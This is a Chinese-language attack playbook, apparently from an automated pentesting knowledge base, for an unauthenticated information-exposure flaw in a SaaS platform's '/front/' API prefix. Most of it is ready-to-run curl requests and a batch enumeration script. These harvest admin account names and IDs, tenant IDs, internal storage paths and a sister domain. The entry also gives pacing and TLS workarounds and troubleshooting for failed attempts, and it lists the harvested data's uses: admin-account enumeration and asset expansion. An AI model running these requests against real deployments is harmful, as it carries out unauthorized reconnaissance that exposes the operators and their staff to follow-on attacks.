# saas-system/front 前端配置接口整前缀零鉴权：后台管理 DTO 审计字段 + 内部 OSS 路径 + originDomain 外泄

- 来源：task#158 / finding_id=1200（verdict=verified，status=confirmed）/ 2026-11-10
- 类别：info-expose / low
- 关联：kb#586（同族 saas-system/front 的 appInstallConf/get + appDowload/get 匿名读与 APK 下载，另一部署）。本条补充的不是同一个利用点：本条打「配置类端点把后台审计 DTO 字段序列化给匿名调用方」+「整前缀本匿名」，并给出 kb#586 判据 4 的实测答案（多端点一致匿名 ⇒ 整前缀本匿名，不是精确路径白名单遗漏）。

## 0) 前置条件

- 目标是 saas-system 系 SaaS 平台，路径形如 `/api/saas-system/front/*`；同族特征：响应头/前端 JS 出现 `saas-version: 6.2.8`、`h5v: 6.2.9.1`。
- 本条实测**不需要任何凭据**：无 Saas-Auth、无 Authorization、无 Cookie；连同族常用的 Basic 客户端标识也可以不带（带不带响应一致）。
- 边缘强制 TLS1.2（TLS1.3 会被间歇掐断）；串行 ≥1.5s，不要并发。
- 入口：`https://<TARGET_HOST>/`；本环境经平台 mitm 127.0.0.1:21128，或直连边缘 IP:443 + SNI + TLS1.2。

## 1) 先打 NHF / 挂载基线（必做，排除网关伪造 200）

```http
POST /api/saas-system/front/zzznotexist<rand> HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/json;charset=UTF-8

{}
```

```text
200 len=96
{"code":404,"success":false,"data":{},"msg":"No handler found for POST /front/zzznotexist<rand>"}
```

判据：NHF 是独立 404 码型（HTTP 200 但 body code=404 + No handler found），与业务 JSON（`code:200, success:true, data非空`）明确分叉。这一步不成立，后面所有「200」都不能当命中。

## 2) 主证据 A：后台管理 DTO 审计字段外泄（无任何鉴权头）

```bash
curl -sk --tlsv1.2 --tls-max 1.2 -X POST \
  "https://<TARGET_HOST>/api/saas-system/front/tenantPlatH5Banner7/list" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{"type":1}' -w '\n[%{http_code} %{size_download}]\n'
```

```json
200 len≈2793
{"code":200,"success":true,"data":[{
  "id":"<snowflake-id>","createTime":"<ts>","modifyTime":"<ts>",
  "version":1,"deleted":false,
  "tenantId":"<TENANT>","tenantPlatId":"<PLAT>",
  "creatorId":"<uid>","creatorUsername":"<OPERATOR>",
  "modifierId":"<uid>","modifierUsername":"<OPERATOR>",
  "picUrl":"https://<OSS_DOMAIN>/oss/<TENANT>-saas/<yyyyMMdd>/thumbnail<snowflake>.js"
}],"msg":"操作成功"}
```

判据：未认证响应里出现 `creatorId/creatorUsername/modifierId/modifierUsername/version/deleted`（后台审计字段）与 `tenantId/tenantPlatId`（租户归属），这些不是前端横幅展示所需，属 DTO 过度序列化。

## 3) 主证据 B：appInstallConf/get 内部 OSS 路径 + originDomain

```bash
curl -sk --tlsv1.2 --tls-max 1.2 -X POST \
  "https://<TARGET_HOST>/api/saas-system/front/appInstallConf/get" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{}' -w '\n[%{http_code} %{size_download}]\n'
```

```json
200 len≈1776
{"id":"<snowflake-id>","version":75,"deleted":false,
 "creatorId":<uid>,"creatorUsername":"<OPERATOR>",
 "modifierId":<uid>,"modifierUsername":"<OPERATOR>",
 "tenantId":<TENANT>,"tenantPlatId":<PLAT>,"enabled":true,
 "andriodUrl":"app-install/<APK_FILENAME>",
 "iosUrl":"<TENANT>-app-install/<yyyyMMdd>/<32hex>.ipa",
 "androidFileName":"<APK_FILENAME>","iosFileName":"<IPA_FILENAME>",
 "originDomain":"<OTHER_BRAND_DOMAIN>","code":"<num>"}
```

判据：`code:200` 且含上述字段。重点不在安装包本身（见 kb#586），而在于：
- 泄露内部对象存储目录命名规则：`<tenantId>-app-install/<yyyyMMdd>/<32hex>.ipa`、`<tenantId>-saas/<yyyyMMdd>/thumbnail<雪花id>.js`；
- `originDomain` 是主站品牌之外的另一个域名，可直接扩展同主体资产面；
- `creatorUsername/modifierUsername/creatorId/modifierId` 是后台运营账号名与 id，可直接作为管理端账号枚举、agent 身份分支的素材。

## 4) 整前缀匿名批量确认（回答 kb#586 判据 4）

| 端点 | body | 期望 |
|---|---|---|
| `/api/saas-system/front/tenantPlatH5Banner7/list` | `{"type":1}` | 200 len≈2793，data[] 含后台审计字段 |
| `/api/saas-system/front/appInstallConf/get` | `{}` | 200 len≈1776，含 originDomain/内部 OSS 路径 |
| `/api/saas-system/front/tenantPlatLogoManage/get` | `{"deviceType":1,"templateNo":7}` | 200 len≈185，picUrl |
| `/api/saas-system/front/tenantPlatRegistBannerManage/list` | `{}` | 200 len≈164，picUrl |
| `/api/saas-system/front/platTemplateHomeMenu/list` | `{"device":1,"platTemplateId":"7"}` | 200 len≈673，导航菜单 |
| `/api/saas-system/template7/front/tenantPlatLobbyH5ImgManage/home` | `{"platTemplateId":7,"device":1,"isLogin":false}` | 200 len≈92686，全量大厅运营配置 |
| `/api/saas-system/front/appDowload/get` | `{}` | 200 len≈57，code=400「终端类型ID不能为空」（参数级，真实字段名是 `deviceType`） |

一键批量：

```bash
B="https://<TARGET_HOST>"; C='Content-Type: application/json;charset=UTF-8'
while IFS='|' read -r p b; do
  printf '%-70s ' "$p"
  curl -sk --tlsv1.2 --tls-max 1.2 -X POST "$B$p" -H "$C" --data-binary "$b" -o /tmp/o.$$ -w '%{http_code} %{size_download}\n'
  head -c 160 /tmp/o.$$; echo; sleep 1.5
done <<'EOF'
/api/saas-system/front/tenantPlatH5Banner7/list|{"type":1}
/api/saas-system/front/appInstallConf/get|{}
/api/saas-system/front/tenantPlatLogoManage/get|{"deviceType":1,"templateNo":7}
/api/saas-system/front/tenantPlatRegistBannerManage/list|{}
/api/saas-system/front/platTemplateHomeMenu/list|{"device":1,"platTemplateId":"7"}
/api/saas-system/template7/front/tenantPlatLobbyH5ImgManage/home|{"platTemplateId":7,"device":1,"isLogin":false}
EOF
```

判据：多个不同 handler 都匿名 200 + 非空业务 JSON ⇒「整前缀本匿名」；只有单点 200、其余 10001/NHF ⇒ 更像精确路径白名单遗漏（参见 kb#586）。`sport-home` 与 `home` 同参同字节（200 len≈92686），可作同目录一致性对照。

## 5) 判据汇总（三条同时成立才算）

1. NHF 基线：随机路径 200 但 body `code:404` + `No handler found for POST /front/...`。
2. 匿名（无 Saas-Auth / 无 Authorization / 无 Cookie）请求返回 200 + `code:200` + `data` 非空。
3. `data` 内出现后台审计字段（creatorId/creatorUsername/modifierId/modifierUsername/version/deleted）或内部 OSS 路径/originDomain。

## 6) 影响与定级边界

- 可稳定取得：租户/平台号（tenantId/tenantPlatId）、后台运营账号名与 id、内部对象存储路径与命名规则、originDomain 品牌外域名。
- 用途：管理端账号名枚举、agent 身份分支的账号素材、对象路径猜测、同主体资产扩展。
- **未主张**：跨租户读取（本轮未做 body 内 `tenantPlatId`/`tenantId` 变更测试，返回值恒为本租户）；无 appkey/secret/私钥级字段。故按 info-expose / low 登记。
- 如判定这些配置本就应未登录可读（大厅/横幅/安装包本身必须未登录可读），则实质只剩「后台审计字段过度序列化」，影响应下调至 informational。

## 7) 失败时的常见原因

- `code:404 / No handler found`：路径写错，或该部署无此 handler；先用 NHF 基线确认前缀真实存在。
- `code:10001/10002`：该部署已把前缀纳入令牌闸（已修补/版本不同）。
- `code:400「终端类型ID不能为空」`：handler 存在但字段名不对；Logo/appDowload 族用 `deviceType`，不是 `device`/`terminalTypeId`/`typeId`。
- 59B「非法请求」：同族其它 saas 前缀要求 `Origin-Domain: <站点域名>`；front 前缀实测可完全光头，但若目标要求就补上。
- `SSL UNEXPECTED_EOF_WHILE_READING` / 连接重置：TLS1.3 被边缘掐断，锁 TLS1.2 重试并降速。
- 200 但 `data` 为空：该租户无配置；换端点或换租户再看。